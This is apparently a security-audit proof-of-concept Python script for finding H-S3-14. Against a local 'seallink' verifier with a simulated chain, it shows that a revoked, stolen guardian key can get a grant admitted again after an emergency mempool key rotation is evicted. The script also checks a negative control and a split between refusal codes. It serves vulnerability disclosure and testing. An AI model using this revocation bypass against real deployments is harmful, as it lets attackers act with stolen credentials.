#!/usr/bin/env python3
"""PoC for H-S3-14 (Class I — HIGH):
Mempool-Eviction Resurrection of Revoked Guardian `link.grant` Key `K_A`
& 3-Way Refusal-Code Divergence (`GUARDIAN_INACTIVE` / `WIRE_SIGNATURE` / `NAME_ROLE_CHANGED`).

Proves LIVE against unmodified tools/seallink_verifier.py `admit_and_reserve`
(with strict Draft 2020-12 JSON Schema validation ENABLED):
  1. Guardian G_1's hot link.grant key K_A is compromised; attacker holds a valid ward
     seallink-grant/1 signed by G_1 under K_A (`recent_block` at h=749900).
  2. G_1 broadcasts an emergency mempool OP_NAME_UPDATE rotating `link.grant` K_A -> K_B.
  3. Call #1 (`admit_and_reserve` while mempool rotation is visible):
     - `verify_ward_approvals` (L9319-9323) calls `resolve_role_policy` -> returns `NAME_ROLE_CHANGED`,
       which L9322 collapses to `GUARDIAN_INACTIVE` and returns IMMEDIATELY with **0 durable
       NAME_ROLE_CHANGED closures written to FencedJournal (`journal.pos == 0`)**!
  4. Mempool rotation tx is evicted (or 1-block reorged) before mining.
  5. Call #2 (`admit_and_reserve` on the SAME FencedJournal after mempool eviction):
     - With 0 closures persisted on Call #1, `admit_and_reserve` **ADMITS the revoked ward grant
       signed by stolen K_A**, violating SL-ARCH-003 & SL-IDEN-004!
  6. Negative Control (Autonomous issuer): Identical mempool `link.grant` K_A -> K_B rotation
     on an autonomous issuer returns `NAME_ROLE_CHANGED`, persists durable `NAME_ROLE_CHANGED`
     closure (`journal.pos == 1`), and STILL REFUSES `NAME_ROLE_CHANGED` after mempool eviction!
  7. Refusal-Code Divergence Check: Confirmed guardian rotation BEFORE `recent_block` returns
     `WIRE_SIGNATURE` (L9336), AFTER `recent_block` returns `GUARDIAN_INACTIVE` (L9323), and
     NEVER `NAME_ROLE_CHANGED`!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    FencedJournal,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-14:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-14:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def main() -> None:
    tip_h = 750000
    now = 1770000000
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    fund_k = _kp("funder")
    fund_txid = _h32("fund")
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kd, ka, kc, kw_o, k_bs, k_ss = _kp("disp"), _kp("arb"), _kp("chal"), _kp("ward"), _kp("bs"), _kp("ss")
    kg1_o, kg1_ka, kg1_kb, kg1_s = _kp("g1-o"), _kp("g1-ka"), _kp("g1-kb"), _kp("g1-s")
    k_exec, k_rcpt, k_seal = _kp("exec"), _kp("rcpt"), _kp("gseal")
    k_auto_o, k_auto_ka, k_auto_kb = _kp("auto-o"), _kp("auto-ka"), _kp("auto-kb")

    ch: dict[str, Any] = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(748000),
                "block_time": btimes["748000"],
                "confirmed_height": 748000,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1_000_000}},
            }
        },
    }

    def w_in(ptx: str = fund_txid, pv: int = 0, ki: dict[str, Any] = fund_k) -> dict[str, Any]:
        return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None) -> None:
        outs = copy.deepcopy(outputs)
        if opret is not None and "0" not in outs:
            outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
        ch["txs"][txid] = {
            "block_hash": _bh(h),
            "block_time": btimes[str(h)],
            "confirmed_height": h,
            "inputs": inputs if inputs is not None else [w_in()],
            "outputs": outs,
        }

    def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
        rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        ch["names"][name] = rec
        return rec

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748100)

    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    g1_rec_n = add_name("id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_ka["xonly"]}}, 748000, 748100)

    auto_reg = {"txid": _h32("auto-fu"), "vout": 0}
    auto_rec_n = add_name("id/auto1", auto_reg, k_auto_o["owner_pol"], {"link": {"grant": k_auto_ka["xonly"]}}, 748000, 748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = _h32("bs"), _h32("ss"), _h32("ros"), _h32("vac"), _h32("rs")
    add_tx(bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    ds1 = _h32("ds1")
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(ds1, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("orig-atx")
    add_tx(orig_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())
    w_reg = {"txid": _h32("w-fu"), "vout": 0}
    w_bnd = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main", "origin_id": oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1, "type": "seallink-name-binding/1"}
    bind_tx = _h32("bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(bind_tx, 748500, {}, inputs=[w_in(bseal_tx, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name("id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": oid}}, 748400, 748600)

    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"])}
    act_spk = sl.compile_script_policy(act_pol)[0].hex()
    g1_rec_p = {
        "activation_mode": "initial",
        "active_policy": act_pol,
        "active_vout": 1,
        "genesis": GENESIS,
        "guardian": g1_pin,
        "issuer": iss_role_pin,
        "network": "main",
        "origin_id": oid,
        "prev_outpoint": {"txid": vac_tx, "vout": 0},
        "revision": 1,
        "slot": 1,
        "term": {"mode": "indefinite"},
        "type": "seallink-guardian/1",
    }
    g1_rec_env = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
    g1_assent_p = {
        "expires_at": btimes["748700"] + 3600,
        "genesis": GENESIS,
        "issued_at": btimes["748700"] - 60,
        "network": "main",
        "nonce": _h32("ga1"),
        "party_id": "g1",
        "party_name": "id/g1",
        "party_role": "guardian",
        "target_id": sl.object_id(g1_rec_p),
        "target_type": "seallink-guardian/1",
        "type": "seallink-assent/1",
    }
    g1_assent_env = sl.sign_envelope(g1_assent_p, [kg1_ka["sk"]])
    act_tx = _h32("act1")
    ch["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = act_tx
    add_tx(
        act_tx,
        748700,
        {"1": {"script_pubkey_hex": act_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opret=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_env)).hex(),
    )

    ob = {
        "guardian_assents": [g1_assent_env],
        "guardian_records": [g1_rec_env],
        "initial_guardian_disclosures": {"1": {"salt_hex": ds1}},
        "name_binding": w_bnd,
        "name_binding_txid": bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
    }

    # Build ward grant (window_only) + invocation for admit_and_reserve
    exec_cfg = {
        "key": k_exec["xonly"],
        "name": "id/exec",
        "pinned_ward_origin_id": oid,
        "action_profiles": {"demo/read": {"require_seal": False, "risk_class": 2, "target_authority": None}},
    }
    ward_gp = {
        "capabilities": [{"action": "demo/read", "target": "demo:item1"}],
        "executor": {"key": k_exec["xonly"], "name": "id/exec"},
        "genesis": GENESIS,
        "guardian_context": {"event_class": "contract_assent", "origin_id": oid, "revision": 1, "ward_name": "id/ward1"},
        "issuer": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg},
        "network": "main",
        "not_after_height": tip_h + 5,
        "not_before_height": 749995,
        "recent_block": _bh(749995),
        "recipient": {"key": k_rcpt["xonly"], "mode": "key"},
        "revocation": {"mode": "window_only"},
        "type": "seallink-grant/1",
    }
    dig_w = sl.guardian_approval_digest(ward_gp, 1, "id/g1")
    ward_grant = {
        "guardian_approvals": [
            {"guardian_name": "id/g1", "revision": 1, "signatures": {"policy": {"m": 1, "pks": [kg1_ka["xonly"]]}, "sigs": [{"pk": kg1_ka["xonly"], "sig": sl.schnorr_sign(dig_w, kg1_ka["sk"])}]}, "slot": 1}
        ],
        "payload": ward_gp,
    }
    inv_w = sl.sign_envelope(
        {
            "action": "demo/read",
            "arguments": {},
            "executor": {"key": k_exec["xonly"], "name": "id/exec"},
            "exp": now + 300,
            "genesis": GENESIS,
            "iat": now - 10,
            "network": "main",
            "nonce": _h32("inv-w-1"),
            "proof_path": [{"grant_id": sl.object_id(ward_gp)}],
            "target": "demo:item1",
            "type": "seallink-invocation/1",
        },
        [k_rcpt["sk"]],
    )

    v = Tier1Verifier(
        allow_window_only=True,
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    # Mempool rotation of G_1's link.grant: K_A -> K_B!
    ch_mp_g1 = copy.deepcopy(ch)
    g1_last = ch_mp_g1["names"]["id/g1"]["updates"][-1]
    ch_mp_g1["names"]["id/g1"]["mempool_updates"] = [{
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kg1_o["p2wpkh_spk"]), name=b"id/g1", value=sl.jcs_encode({"link": {"grant": kg1_kb["xonly"]}})).hex(),
        "owner_policy": kg1_o["owner_pol"],
        "prev_input": {"sighash_bytes": [0x01], "txid": g1_last["txid"], "vout": 0, "witness_policy": kg1_o["owner_pol"]},
        "txid": _h32("g1-mp-rot"),
        "vout": 0,
    }]

    j_ward = FencedJournal(_h32("j-ward"), chain_scope=("main", GENESIS))
    bundle_w = {"grants": [ward_grant], "origin_bundle": ob}

    # Call #1: Mempool rotation visible -> refuses GUARDIAN_INACTIVE with ZERO closures written!
    r1 = v.admit_and_reserve(inv_w, bundle_w, ChainView(ch_mp_g1), j_ward, exec_cfg)
    assert r1.verdict == "REFUSE" and r1.refusal_code == "GUARDIAN_INACTIVE", r1
    assert j_ward.pos == 0, f"expected 0 closures written (bug!), got {j_ward.pos}"

    # Call #2: Mempool rotation EVICTED (back to ch) -> SAME FencedJournal ADMITS revoked K_A!!
    r2 = v.admit_and_reserve(inv_w, bundle_w, ChainView(ch), j_ward, exec_cfg)
    assert r2.verdict == "ADMIT", r2
    print("[EXPLOIT CONFIRMED — Mempool Resurrection] Guardian G_1 mempool link.grant rotation K_A->K_B refused GUARDIAN_INACTIVE with 0 closures (journal.pos==0); after mempool eviction, stolen K_A RESURRECTS and ADMITS ward grant!")

    # Negative Control: Autonomous issuer mempool link.grant rotation K_A -> K_B persists durable NAME_ROLE_CHANGED and DOES NOT resurrect!
    auto_gp = {
        "capabilities": [{"action": "demo/read", "target": "demo:item1"}],
        "executor": {"key": k_exec["xonly"], "name": "id/exec"},
        "genesis": GENESIS,
        "issuer": {"name": "id/auto1", "owner_policy": k_auto_o["owner_pol"], "registration": auto_reg, "role_policy": {"m": 1, "pks": [k_auto_ka["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 5,
        "not_before_height": 749995,
        "recent_block": _bh(749995),
        "recipient": {"key": k_rcpt["xonly"], "mode": "key"},
        "revocation": {"mode": "window_only"},
        "type": "seallink-grant/1",
    }
    auto_grant = sl.sign_envelope(auto_gp, [k_auto_ka["sk"]])
    inv_a = sl.sign_envelope(
        {
            "action": "demo/read",
            "arguments": {},
            "executor": {"key": k_exec["xonly"], "name": "id/exec"},
            "exp": now + 300,
            "genesis": GENESIS,
            "iat": now - 10,
            "network": "main",
            "nonce": _h32("inv-a-1"),
            "proof_path": [{"grant_id": sl.object_id(auto_gp)}],
            "target": "demo:item1",
            "type": "seallink-invocation/1",
        },
        [k_rcpt["sk"]],
    )
    ch_mp_a = copy.deepcopy(ch)
    a_last = ch_mp_a["names"]["id/auto1"]["updates"][-1]
    ch_mp_a["names"]["id/auto1"]["mempool_updates"] = [{
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_auto_o["p2wpkh_spk"]), name=b"id/auto1", value=sl.jcs_encode({"link": {"grant": k_auto_kb["xonly"]}})).hex(),
        "owner_policy": k_auto_o["owner_pol"],
        "prev_input": {"sighash_bytes": [0x01], "txid": a_last["txid"], "vout": 0, "witness_policy": k_auto_o["owner_pol"]},
        "txid": _h32("auto-mp-rot"),
        "vout": 0,
    }]
    j_auto = FencedJournal(_h32("j-auto"), chain_scope=("main", GENESIS))
    ra1 = v.admit_and_reserve(inv_a, {"grants": [auto_grant]}, ChainView(ch_mp_a), j_auto, exec_cfg)
    assert ra1.verdict == "REFUSE" and ra1.refusal_code == "NAME_ROLE_CHANGED" and j_auto.pos == 1, (ra1, j_auto.pos)
    ra2 = v.admit_and_reserve(inv_a, {"grants": [auto_grant]}, ChainView(ch), j_auto, exec_cfg)
    assert ra2.verdict == "REFUSE" and ra2.refusal_code == "NAME_ROLE_CHANGED", ra2
    print("[PASS] Negative control (autonomous issuer): mempool rotation persists durable NAME_ROLE_CHANGED (journal.pos==1) and stays REFUSED after eviction!")

    # Refusal-code divergence check: confirmed G_1 rotation BEFORE recent_block (h=749850 < 749900) -> WIRE_SIGNATURE (vs GUARDIAN_INACTIVE after recent_block vs NAME_ROLE_CHANGED on autonomous)!
    ch_pre_rot = copy.deepcopy(ch)
    g1_u_pre = ch_pre_rot["names"]["id/g1"]["updates"]
    g1_u_pre.append({
        "block_hash": _bh(749850),
        "block_time": btimes["749850"],
        "confirmed_height": 749850,
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kg1_o["p2wpkh_spk"]), name=b"id/g1", value=sl.jcs_encode({"link": {"grant": kg1_kb["xonly"]}})).hex(),
        "owner_policy": kg1_o["owner_pol"],
        "prev_input": {"sighash_bytes": [0x01], "txid": g1_u_pre[-1]["txid"], "vout": 0, "witness_policy": kg1_o["owner_pol"]},
        "txid": _h32("g1-conf-rot"),
        "vout": 0,
    })
    r_pre = v.admit_and_reserve(inv_w, bundle_w, ChainView(ch_pre_rot), FencedJournal(_h32("j-pre"), chain_scope=("main", GENESIS)), exec_cfg)
    assert r_pre.verdict == "REFUSE" and r_pre.refusal_code == "WIRE_SIGNATURE", r_pre
    print("[CONFIRMED — 3-Way Refusal Code Split] Guardian link.grant rotation returns GUARDIAN_INACTIVE (post-recent_block) vs WIRE_SIGNATURE (pre-recent_block) vs NAME_ROLE_CHANGED (autonomous)!")
    print("ALL H-S3-14 ASSERTIONS PASSED (Class I — HIGH).")


if __name__ == "__main__":
    main()
